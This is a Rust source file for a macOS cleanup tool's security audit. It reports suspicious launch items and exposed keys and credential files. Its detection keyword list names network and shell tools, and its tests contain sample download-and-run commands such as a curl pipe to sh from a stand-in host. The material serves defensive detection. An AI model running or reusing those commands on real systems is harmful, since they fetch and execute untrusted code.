//! The security audit: report-first, never automatic.
//!
//! pcleaner does not judge malware — Gatekeeper and XProtect already do that.
//! It reports the patterns adware and rootkits leave behind and the places private
//! material is routinely forgotten, in plain language, and lets you decide.
//! Removal always goes to the Trash, and only LaunchAgents/LaunchDaemons plists
//! or stray key files from `guard.rs`'s fixed locations are ever removed.

use crate::model::{Category, Group, Item, Protected};
use crate::util::{expand, home, run, tilde};
use rayon::prelude::*;
use std::fs;
use std::path::{Path, PathBuf};
use std::time::Duration;

pub fn categories() -> Vec<Category> {
    std::thread::scope(|s| {
        let persistence = s.spawn(persistence);
        let secrets = s.spawn(secrets);
        let mut cats = persistence.join().unwrap_or_default();
        cats.extend(secrets.join().unwrap_or_default());
        cats
    })
}

// ── Persistence: background items worth a look ────────────────────────────────

/// Launch items live in exactly these folders.
const LAUNCH_DIRS: &[&str] = &["Library/LaunchAgents", "Library/LaunchDaemons"];

/// launchd's own search path for a bare program name (launchd.plist(5): execvp semantics).
const LAUNCHD_PATH: &str = "/usr/bin:/bin:/usr/sbin:/sbin";

/// Programs that run whatever code their arguments hand them.
const INTERPRETERS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "csh", "tcsh", "fish", "perl", "ruby", "osascript", "node", "php", "python",
];

/// What a launch item runs: the resolved program and its arguments (argv[1..]).
#[derive(Debug)]
struct Launch {
    /// The program as written in the plist.
    raw: String,
    /// Resolved: `~` expanded, bare names looked up on launchd's PATH.
    program: PathBuf,
    args: Vec<String>,
}

fn launch_of(json: &serde_json::Value) -> Option<Launch> {
    let argv: Vec<String> = json
        .get("ProgramArguments")
        .and_then(|v| v.as_array())
        .map(|a| a.iter().filter_map(|v| v.as_str().map(str::to_string)).collect())
        .unwrap_or_default();
    let raw = json.get("Program").and_then(|v| v.as_str()).map(str::to_string).or_else(|| argv.first().cloned())?;
    let search = json
        .get("EnvironmentVariables")
        .and_then(|e| e.get("PATH"))
        .and_then(|v| v.as_str())
        .unwrap_or(LAUNCHD_PATH);
    Some(Launch { program: resolve(&raw, search), raw, args: argv.into_iter().skip(1).collect() })
}

/// A program path as launchd would find it: bare names are searched on `search`.
fn resolve(raw: &str, search: &str) -> PathBuf {
    if raw.contains('/') {
        return expand(raw);
    }
    search
        .split(':')
        .filter(|d| !d.is_empty())
        .map(|d| expand(d).join(raw))
        .find(|p| fs::metadata(p).is_ok_and(|m| m.is_file()))
        .unwrap_or_else(|| PathBuf::from(raw))
}

fn persistence() -> Vec<Category> {
    let mut cat = Category::new(
        "security:persistence",
        Group::Security,
        "Launch items worth a look",
        "Background agents and daemons (LaunchAgents/LaunchDaemons) whose program is gone, runs from a \
            temporary folder, is a plain script or an inline shell command that downloads or decodes code, \
            has no valid code signature, or carries an Apple-style name without being Apple's. Signed apps \
            you installed are not listed.",
        "Removing an item moves its plist to the Trash, so it no longer starts on login. The programs behind \
            it are never deleted.",
    );
    cat.default_on = false;

    let home = home();
    let mut plists: Vec<PathBuf> = Vec::new();
    for dir in LAUNCH_DIRS {
        plists.extend(children(&home.join(dir)));
    }
    for dir in ["/Library/LaunchAgents", "/Library/LaunchDaemons"] {
        plists.extend(children(Path::new(dir)));
    }
    plists.retain(|p| p.extension().is_some_and(|e| e == "plist"));

    let findings: Vec<(PathBuf, String, bool)> = plists
        .par_iter()
        .filter_map(|plist| {
            let launch = launch_of(&plist_json(plist)?)?;
            let reasons = check_persistence(plist, &launch, &home);
            if reasons.is_empty() {
                return None;
            }
            // Root-owned launch folders cannot be changed from here: report with the fix instead.
            Some((plist.clone(), reasons.join("; "), !movable(plist)))
        })
        .collect();

    for (path, reason, locked) in findings {
        if locked {
            let fix = format!("sudo trash {}", shell_quote(&path.to_string_lossy()));
            cat.protected.push(Protected {
                path,
                size: 0,
                reason: format!("{reason} — in a root-owned folder: remove it yourself with `{fix}`"),
                forceable: false,
                project: None,
            });
        } else {
            cat.items.push(Item::new(path, reason));
        }
    }
    if cat.items.is_empty() && cat.protected.is_empty() {
        return vec![];
    }
    vec![cat]
}

/// Part of macOS itself (sealed system volume or its standard tool folders).
fn is_system(path: &Path) -> bool {
    ["/System", "/usr", "/bin", "/sbin", "/Library/Apple"].iter().any(|d| path.starts_with(d))
}

fn suspicious_dir(path: &Path, home: &Path) -> Option<PathBuf> {
    [
        PathBuf::from("/tmp"),
        PathBuf::from("/private/tmp"),
        PathBuf::from("/var/tmp"),
        PathBuf::from("/private/var/tmp"),
        PathBuf::from("/Users/Shared"),
        home.join("Downloads"),
        home.join("Desktop"),
        home.join(".cache"),
        home.join(".Trash"),
    ]
    .into_iter()
    .find(|d| path.starts_with(d))
}

fn is_script(path: &Path) -> bool {
    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
    [".sh", ".py", ".pl", ".rb", ".command", ".tool", ".zsh", ".bash", ".js", ".scpt", ".applescript", ".php"]
        .iter()
        .any(|s| name.ends_with(s))
}

/// The interpreter family of a program (python3.12 → "python"), if it is one.
fn interpreter(path: &Path) -> Option<&'static str> {
    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
    // python3, python3.12, perl5.34, ruby3…: the family name plus a version.
    INTERPRETERS
        .iter()
        .find(|i| name.strip_prefix(**i).is_some_and(|rest| rest.chars().all(|c| c.is_ascii_digit() || c == '.')))
        .copied()
}

/// The flag that makes `family` run its next argument as code.
fn inline_flag(family: &str, arg: &str) -> bool {
    if !arg.starts_with('-') || arg.starts_with("--") {
        return false;
    }
    match family {
        // Shells take bundled flags: -c, -lc, -ic… (but -e alone is errexit, not code).
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "csh" | "tcsh" | "fish" => arg.contains('c'),
        "python" => arg.ends_with('c'),
        "php" => arg.ends_with('r'),
        _ => arg.ends_with('e'), // perl, ruby, osascript, node
    }
}

fn exists(path: &Path) -> bool {
    fs::symlink_metadata(path).map(|m| !m.is_dir()).unwrap_or(false)
}

/// Signed by Apple itself (not merely signed).
fn apple_signed(program: &Path) -> bool {
    run(&["/usr/bin/codesign", "--verify", "-R=anchor apple", &program.to_string_lossy()], Duration::from_secs(6))
        .is_some()
}

/// Why a launch item is worth a look; empty means it looks ordinary.
fn check_persistence(plist: &Path, launch: &Launch, home: &Path) -> Vec<String> {
    // Adware likes Apple-style names: the name alone earns no trust, only what it runs.
    let apple = plist.file_name().is_some_and(|n| n.to_string_lossy().starts_with("com.apple."));
    let program = &launch.program;
    if !exists(program) {
        return vec![if launch.raw.contains('/') {
            format!("its program is gone ({})", tilde(program))
        } else {
            format!("its program `{}` is not found on launchd's search path", launch.raw)
        }];
    }
    let system = is_system(program);
    let mut reasons = vec![];
    if let Some(dir) = suspicious_dir(program, home) {
        reasons.push(format!("its program runs from {} — an unusual place for a login item", tilde(&dir)));
    }
    if is_script(program) {
        reasons.push("it runs a plain script, not a signed app".into());
    } else if apple && !system {
        if !apple_signed(program) {
            reasons.push("it is named like one of Apple's own items, but its program is not signed by Apple".into());
        }
    } else if !system {
        let verified = run(&["/usr/bin/codesign", "--verify", "--strict", &program.to_string_lossy()], Duration::from_secs(6));
        if verified.is_none() {
            reasons.push("its code signature is missing or invalid".into());
        }
    }
    if let Some(family) = interpreter(program) {
        reasons.extend(argument_reasons(program, family, &launch.args, apple, home));
    }
    reasons
}

/// What an interpreter (sh, python, osascript…) is told to run: an inline command or a script file.
fn argument_reasons(program: &Path, family: &str, args: &[String], apple: bool, home: &Path) -> Vec<String> {
    let interp = program.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    let mut reasons = vec![];
    let mut it = args.iter();
    while let Some(arg) = it.next() {
        // `sh -c CODE`, `python -c CODE`, `perl -e CODE`, `osascript -e CODE`; also bundled flags like `-lc`.
        if inline_flag(family, arg) {
            if let Some(code) = it.next() {
                if suspicious_inline(code) {
                    reasons.push(format!("it runs an inline {interp} command that fetches, decodes or hides code: `{}`", shorten(code, 80)));
                } else if apple {
                    reasons.push(format!("it is named like one of Apple's own items, but runs an inline {interp} command"));
                }
            }
            break;
        }
        if arg.starts_with('-') {
            continue; // a flag of the interpreter itself
        }
        // The first plain argument is the script; anything after it is the script's own arguments.
        let script = expand(arg);
        if let Some(dir) = suspicious_dir(&script, home) {
            reasons.push(format!("its script runs from {} — an unusual place for a login item", tilde(&dir)));
        }
        if script.is_absolute() && !exists(&script) {
            reasons.push(format!("its script is gone ({})", tilde(&script)));
        } else if apple && !is_system(&script) {
            reasons.push(format!("it is named like one of Apple's own items, but runs a script outside macOS ({})", tilde(&script)));
        }
        break;
    }
    reasons
}

/// Inline code that downloads, decodes, pipes into a shell or lives in a temporary folder.
fn suspicious_inline(code: &str) -> bool {
    let lower = code.to_lowercase();
    const WORDS: &[&str] = &["curl", "wget", "base64", "openssl", "nc", "ncat", "eval", "xxd"];
    const PARTS: &[&str] = &[
        "/tmp/", "/private/tmp/", "/var/tmp/", "/users/shared/", "/dev/tcp/", "do shell script",
        "|sh", "| sh", "|bash", "| bash", "|zsh", "| zsh", "|python", "| python", "|osascript", "| osascript",
    ];
    let has_word = lower
        .split(|c: char| !(c.is_ascii_alphanumeric() || c == '_'))
        .any(|w| WORDS.contains(&w));
    has_word || PARTS.iter().any(|p| lower.contains(p))
}

fn shorten(s: &str, max: usize) -> String {
    let flat: String = s.split_whitespace().collect::<Vec<_>>().join(" ");
    if flat.chars().count() <= max {
        return flat;
    }
    format!("{}…", flat.chars().take(max).collect::<String>())
}

fn plist_json(path: &Path) -> Option<serde_json::Value> {
    let json = run(&["/usr/bin/plutil", "-convert", "json", "-o", "-", &path.to_string_lossy()], Duration::from_secs(4))?;
    serde_json::from_str(&json).ok()
}

/// Moving a file to the Trash needs write access to the folder that holds it.
fn movable(path: &Path) -> bool {
    let Some(parent) = path.parent() else { return false };
    match std::ffi::CString::new(parent.as_os_str().as_encoded_bytes()) {
        Ok(c) => unsafe { libc::access(c.as_ptr(), libc::W_OK) == 0 },
        Err(_) => false,
    }
}

/// Quote a path for pasting into a shell.
fn shell_quote(s: &str) -> String {
    if !s.is_empty() && s.chars().all(|c| c.is_ascii_alphanumeric() || "/._-+@:,%=".contains(c)) {
        return s.to_string();
    }
    format!("'{}'", s.replace('\'', r"'\''"))
}

fn children(dir: &Path) -> Vec<PathBuf> {
    fs::read_dir(dir).map(|rd| rd.flatten().map(|e| e.path()).collect()).unwrap_or_default()
}

fn entries(dir: &Path) -> Vec<(PathBuf, Option<fs::Metadata>)> {
    fs::read_dir(dir)
        .map(|rd| rd.flatten().map(|e| (e.path(), e.metadata().ok())).collect())
        .unwrap_or_default()
}

// ── Secrets: private material sitting where it should not ─────────────────────

fn secrets() -> Vec<Category> {
    let mut cat = Category::new(
        "security:secrets",
        Group::Security,
        "Exposed keys & credentials",
        "Private-looking key, token and credential files sitting at the top level of Downloads, Desktop, \
            Documents or your home folder — where a stray copy is easy to forget. Also: SSH keys readable \
            by others (reported with the fix, never removable from here).",
        "Stray copies are moved to the Trash when you pick them. The real key in ~/.ssh is never touched; \
            if this was your only copy, restore it from the Trash first.",
    );
    cat.default_on = false;

    let home = home();
    for dir in [home.clone(), home.join("Downloads"), home.join("Desktop"), home.join("Documents")] {
        for (path, md) in entries(&dir) {
            let Some(md) = md else { continue };
            if !md.is_file() {
                continue;
            }
            let Some(reason) = secret_reason(&path, &md) else { continue };
            cat.items.push(Item::new(path, reason));
        }
    }

    // Loose permissions on real SSH keys: report, don't remove.
    for path in children(&home.join(".ssh")) {
        if let Some(reason) = loose_ssh_key(&path) {
            cat.protected.push(Protected { path, size: 0, reason, forceable: false, project: None });
        }
    }
    if cat.items.is_empty() && cat.protected.is_empty() {
        return vec![];
    }
    vec![cat]
}

/// A private key in ~/.ssh that group or others can read, with the exact fix.
fn loose_ssh_key(path: &Path) -> Option<String> {
    use std::os::unix::fs::PermissionsExt;
    let md = fs::symlink_metadata(path).ok()?;
    if !md.is_file() || md.permissions().mode() & 0o077 == 0 {
        return None;
    }
    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
    if name.ends_with(".pub") || name.contains("known_hosts") || name.starts_with("authorized_keys") || name.starts_with("config") {
        return None;
    }
    // Only files that really hold a private key: ~/.ssh also keeps notes, sockets and host lists.
    let head = read_head(path, &md, 64 * 1024)?;
    if !has_private_key_block(&head) && !head.starts_with(b"PuTTY-User-Key-File") {
        return None;
    }
    Some(format!(
        "your real SSH key, but readable by group/others — fix with `chmod 600 {}` (reported only)",
        shell_quote(&path.to_string_lossy())
    ))
}

/// The file's content is only in iCloud: reading it would download it.
fn dataless(md: &fs::Metadata) -> bool {
    #[cfg(target_os = "macos")]
    {
        use std::os::macos::fs::MetadataExt;
        flags_dataless(md.st_flags())
    }
    #[cfg(not(target_os = "macos"))]
    {
        let _ = md;
        false
    }
}

fn flags_dataless(flags: u32) -> bool {
    const SF_DATALESS: u32 = 0x4000_0000;
    flags & SF_DATALESS != 0
}

/// The first `max` bytes of a local file; never touches files evicted to iCloud.
fn read_head(path: &Path, md: &fs::Metadata, max: usize) -> Option<Vec<u8>> {
    use std::io::Read;
    if dataless(md) {
        return None;
    }
    let mut buf = Vec::with_capacity(max.min(64 * 1024));
    fs::File::open(path).ok()?.take(max as u64).read_to_end(&mut buf).ok()?;
    Some(buf)
}

/// A PEM private-key header: `-----BEGIN [RSA |EC |OPENSSH |ENCRYPTED ]PRIVATE KEY-----`.
fn has_private_key_block(buf: &[u8]) -> bool {
    const BEGIN: &[u8] = b"-----BEGIN ";
    const END: &[u8] = b"PRIVATE KEY-----";
    let mut rest = buf;
    while let Some(at) = rest.windows(BEGIN.len()).position(|w| w == BEGIN) {
        let after = &rest[at + BEGIN.len()..];
        let line = &after[..after.iter().position(|&b| b == b'\n' || b == b'\r').unwrap_or(after.len()).min(40)];
        if line.ends_with(END) && line[..line.len() - END.len()].iter().all(|b| b.is_ascii_uppercase() || *b == b' ') {
            return true;
        }
        rest = after;
    }
    false
}

/// Why a file looks like private material, or none.
fn secret_reason(path: &Path, md: &fs::Metadata) -> Option<String> {
    let name = path.file_name().map(|n| n.to_string_lossy().to_lowercase()).unwrap_or_default();
    if name == ".ds_store" || name.ends_with(".icloud") || name.ends_with(".txt") && !name.contains("credentials") {
        return None;
    }
    // Templates checked into projects: placeholders, not secrets.
    const TEMPLATES: &[&str] = &[".example", ".sample", ".template", ".dist", ".defaults", ".tmpl"];
    let template = TEMPLATES.iter().any(|t| name.ends_with(t));
    let by_name = if name == ".env" || name.starts_with(".env.") {
        (!template).then(|| "environment file, often full of API tokens".to_string())
    } else if name.ends_with(".key") {
        // Keynote presentations are .key too: a zip file. A real key is never one.
        match read_head(path, md, 4) {
            Some(head) if head.starts_with(b"PK\x03\x04") => None,
            Some(_) => Some("key file".to_string()),
            None => None, // in iCloud only or unreadable: not worth a download to guess
        }
    } else if name.ends_with(".pem") {
        Some("key or certificate file".to_string())
    } else if name.ends_with(".p12") || name.ends_with(".pfx") {
        Some("certificate store".to_string())
    } else if !name.ends_with(".pub")
        && (name.starts_with("id_rsa") || name.starts_with("id_dsa") || name.starts_with("id_ecdsa") || name.starts_with("id_ed25519"))
    {
        Some("looks like an SSH private key".to_string())
    } else if name.ends_with(".keystore") || name.ends_with(".jks") {
        Some("keystore".to_string())
    } else if name == "wallet.dat" {
        Some("crypto wallet file".to_string())
    } else if name.contains("credentials") && !template {
        Some("a file with \"credentials\" in the name — worth checking".to_string())
    } else {
        None
    };
    if by_name.is_some() || template {
        return by_name;
    }
    // Small local files that contain a PEM private-key block.
    if md.len() < 4 * 1024 * 1024 {
        if let Some(head) = read_head(path, md, 64 * 1024) {
            if has_private_key_block(&head) {
                return Some("contains a private-key block".to_string());
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn fixture(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("pcleaner-test-security-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn launch(program: &str, args: &[&str]) -> Launch {
        Launch { raw: program.into(), program: resolve(program, LAUNCHD_PATH), args: args.iter().map(|a| a.to_string()).collect() }
    }

    fn reason_of(dir: &Path, name: &str, content: &[u8]) -> Option<String> {
        let path = dir.join(name);
        fs::write(&path, content).unwrap();
        secret_reason(&path, &fs::symlink_metadata(&path).unwrap())
    }

    #[test]
    fn persistence_reasons() {
        let fake_home = fixture("persistence");
        fs::create_dir_all(fake_home.join("Downloads")).unwrap();
        // A real Apple item running a system program with no code to hand it: nothing to say...
        let plist = Path::new("/Library/LaunchDaemons/com.apple.test.plist");
        assert!(check_persistence(plist, &launch("/usr/bin/osascript", &[]), &fake_home).is_empty());
        // ...but the program having vanished is always worth reporting.
        let gone = fake_home.join("Downloads/vanished-tool");
        let gone = launch(&gone.to_string_lossy(), &[]);
        assert!(check_persistence(Path::new("/x.plist"), &gone, &fake_home).iter().any(|r| r.contains("program is gone")));
        // A script in Downloads is suspicious even when it exists.
        let script = fake_home.join("Downloads/runme.sh");
        fs::write(&script, "echo hi").unwrap();
        let reasons = check_persistence(Path::new("/y.plist"), &launch(&script.to_string_lossy(), &[]), &fake_home);
        assert!(reasons.iter().any(|r| r.contains("plain script")), "{reasons:?}");
        assert!(reasons.iter().any(|r| r.contains("unusual place")), "{reasons:?}");
        fs::remove_dir_all(fake_home).unwrap();
    }

    #[test]
    fn apple_names_earn_no_trust() {
        let fake_home = fixture("apple-names");
        let plist = Path::new("/Library/LaunchAgents/com.apple.update.plist");
        // A system interpreter running a script from /tmp under an Apple-style name.
        let reasons = check_persistence(plist, &launch("/usr/bin/python3", &["/tmp/x.py"]), &fake_home);
        assert!(reasons.iter().any(|r| r.contains("script runs from /tmp")), "{reasons:?}");
        // An Apple-style name on a program that Apple did not sign.
        let tool = fake_home.join("helper");
        fs::write(&tool, "#!/bin/sh\n").unwrap();
        let reasons = check_persistence(plist, &launch(&tool.to_string_lossy(), &[]), &fake_home);
        assert!(reasons.iter().any(|r| r.contains("not signed by Apple")), "{reasons:?}");
        // An Apple-style name with a script outside macOS.
        let script = fake_home.join("agent.py");
        fs::write(&script, "print(1)").unwrap();
        let reasons = check_persistence(plist, &launch("/usr/bin/python3", &["-u", &script.to_string_lossy()]), &fake_home);
        assert!(reasons.iter().any(|r| r.contains("script outside macOS")), "{reasons:?}");
        fs::remove_dir_all(fake_home).unwrap();
    }

    #[test]
    fn interpreter_arguments_are_inspected() {
        let home = fixture("interpreters");
        let plist = Path::new("/Library/LaunchAgents/com.vendor.agent.plist");
        let bad = check_persistence(plist, &launch("/bin/bash", &["-c", "curl -s http://x.example/p | sh"]), &home);
        assert!(bad.iter().any(|r| r.contains("inline bash command")), "{bad:?}");
        let decoded = check_persistence(plist, &launch("/bin/zsh", &["-lc", "echo aGk= | base64 -D | zsh"]), &home);
        assert!(decoded.iter().any(|r| r.contains("inline zsh command")), "{decoded:?}");
        let osa = check_persistence(plist, &launch("/usr/bin/osascript", &["-e", "do shell script \"x\""]), &home);
        assert!(osa.iter().any(|r| r.contains("inline osascript")), "{osa:?}");
        // An ordinary wrapper stays quiet, and so do flags of non-interpreters.
        assert!(check_persistence(plist, &launch("/bin/sh", &["-c", "exec /Applications/Foo.app/Contents/MacOS/foo"]), &home).is_empty());
        assert!(check_persistence(plist, &launch("/usr/bin/rsync", &["-a", "/tmp/x", "/tmp/y"]), &home).is_empty());
        // A missing script is reported.
        let gone = check_persistence(plist, &launch("/usr/bin/python3", &["/opt/nowhere/agent.py"]), &home);
        assert!(gone.iter().any(|r| r.contains("script is gone")), "{gone:?}");
        // `bash -e script` is errexit plus a script, not inline code.
        let script = home.join("job.sh");
        fs::write(&script, "true").unwrap();
        assert!(check_persistence(plist, &launch("/bin/bash", &["-e", &script.to_string_lossy()]), &home).is_empty());
        assert_eq!(interpreter(Path::new("/usr/bin/python3.12")), Some("python"));
        assert_eq!(interpreter(Path::new("/usr/bin/shasum")), None);
        fs::remove_dir_all(home).unwrap();
    }

    #[test]
    fn bare_program_names_follow_launchd_path() {
        let home = fixture("bare");
        let plist = Path::new("/Library/LaunchAgents/com.vendor.x.plist");
        assert_eq!(resolve("ls", LAUNCHD_PATH), PathBuf::from("/bin/ls"));
        assert!(check_persistence(plist, &launch("ls", &[]), &home).is_empty());
        let missing = check_persistence(plist, &launch("pcleaner-no-such-tool", &[]), &home);
        assert!(missing.iter().any(|r| r.contains("not found on launchd's search path")), "{missing:?}");
        fs::remove_dir_all(home).unwrap();
    }

    #[test]
    fn launch_items_parse_from_plist_json() {
        let json = serde_json::json!({
            "ProgramArguments": ["sh", "-c", "true"],
            "EnvironmentVariables": {"PATH": "/nowhere:/bin"}
        });
        let l = launch_of(&json).unwrap();
        assert_eq!(l.program, PathBuf::from("/bin/sh"));
        assert_eq!(l.args, vec!["-c", "true"]);
        let json = serde_json::json!({"Program": "/usr/bin/true", "ProgramArguments": ["true", "-x"]});
        let l = launch_of(&json).unwrap();
        assert_eq!((l.program, l.args), (PathBuf::from("/usr/bin/true"), vec!["-x".to_string()]));
    }

    #[test]
    fn movable_needs_a_writable_folder() {
        use std::os::unix::fs::PermissionsExt;
        let dir = fixture("movable");
        let file = dir.join("x.plist");
        fs::write(&file, "x").unwrap();
        assert!(movable(&file));
        fs::set_permissions(&dir, fs::Permissions::from_mode(0o555)).unwrap();
        assert!(!movable(&file), "a writable file in a read-only folder cannot be moved");
        fs::set_permissions(&dir, fs::Permissions::from_mode(0o755)).unwrap();
        assert!(!movable(Path::new("/Library/LaunchDaemons/x.plist")));
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn shell_quoting() {
        assert_eq!(shell_quote("/Library/LaunchAgents/com.x.plist"), "/Library/LaunchAgents/com.x.plist");
        assert_eq!(shell_quote("/Users/me/My Keys/id"), "'/Users/me/My Keys/id'");
        assert_eq!(shell_quote("/a/it's"), r"'/a/it'\''s'");
    }

    #[test]
    fn secrets_by_name() {
        let dir = fixture("secrets");
        assert!(reason_of(&dir, ".env", b"TOKEN=abc").unwrap().contains("environment"));
        assert!(reason_of(&dir, "notes.txt", b"irrelevant").is_none(), "plain notes are not secrets");
        for template in [".env.example", ".env.sample", ".env.template", "credentials.example"] {
            assert!(reason_of(&dir, template, b"TOKEN=").is_none(), "{template} is a template");
        }
        assert!(reason_of(&dir, ".env.production", b"TOKEN=abc").is_some());
        assert!(reason_of(&dir, "id_ed25519.pub", b"ssh-ed25519 AAAA").is_none(), "public keys are not secrets");
        assert!(reason_of(&dir, ".DS_Store", b"PRIVATE KEY").is_none());
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn keynote_files_are_not_keys() {
        let dir = fixture("keynote");
        assert!(reason_of(&dir, "Talk.key", b"PK\x03\x04rest-of-zip").is_none(), "Keynote presentations are zip files");
        assert!(reason_of(&dir, "server.key", b"-----BEGIN RSA PRIVATE KEY-----\nMIIE").is_some());
        assert!(reason_of(&dir, "der.key", &[0x30, 0x82, 0x04, 0xa4]).is_some(), "binary DER keys still count");
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn only_real_pem_headers_count() {
        let dir = fixture("pem");
        assert!(reason_of(&dir, "crypto-notes.md", b"Never share your private key with anyone.").is_none());
        assert!(reason_of(&dir, "talk.pdf", b"%PDF ... PRIVATE KEY handling ...").is_none());
        assert!(reason_of(&dir, "backup", b"-----BEGIN OPENSSH PRIVATE KEY-----\nb3Bl").unwrap().contains("private-key block"));
        assert!(reason_of(&dir, "enc", b"x\r\n-----BEGIN ENCRYPTED PRIVATE KEY-----\r\n").is_some());
        assert!(reason_of(&dir, "cert", b"-----BEGIN CERTIFICATE-----\n").is_none(), "certificates are public");
        assert!(!has_private_key_block(b"-----BEGIN junk\n... PRIVATE KEY-----"), "header must sit on one line");
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn icloud_only_files_are_never_read() {
        assert!(flags_dataless(0x4000_0000));
        assert!(!flags_dataless(0));
        assert!(!flags_dataless(0x20)); // SF_ARCHIVED and friends are not dataless
    }

    #[test]
    fn ssh_checks_only_real_private_keys() {
        use std::os::unix::fs::PermissionsExt;
        let dir = fixture("ssh");
        let write = |name: &str, content: &[u8], mode: u32| {
            let p = dir.join(name);
            fs::write(&p, content).unwrap();
            fs::set_permissions(&p, fs::Permissions::from_mode(mode)).unwrap();
            p
        };
        let key = write("id_ed25519", b"-----BEGIN OPENSSH PRIVATE KEY-----\n", 0o644);
        let reason = loose_ssh_key(&key).unwrap();
        assert!(reason.contains(&format!("chmod 600 {}", key.display())), "{reason}");
        assert!(loose_ssh_key(&write("google_compute_known_hosts", b"host ssh-rsa AAAA", 0o644)).is_none());
        assert!(loose_ssh_key(&write("notes", b"hello", 0o644)).is_none(), "non-key files are not keys");
        assert!(loose_ssh_key(&write("id_rsa", b"-----BEGIN RSA PRIVATE KEY-----\n", 0o600)).is_none(), "already private");
        assert!(loose_ssh_key(&write("work.ppk", b"PuTTY-User-Key-File-3: ssh-rsa\n", 0o640)).is_some());
        fs::remove_dir_all(dir).unwrap();
    }
}
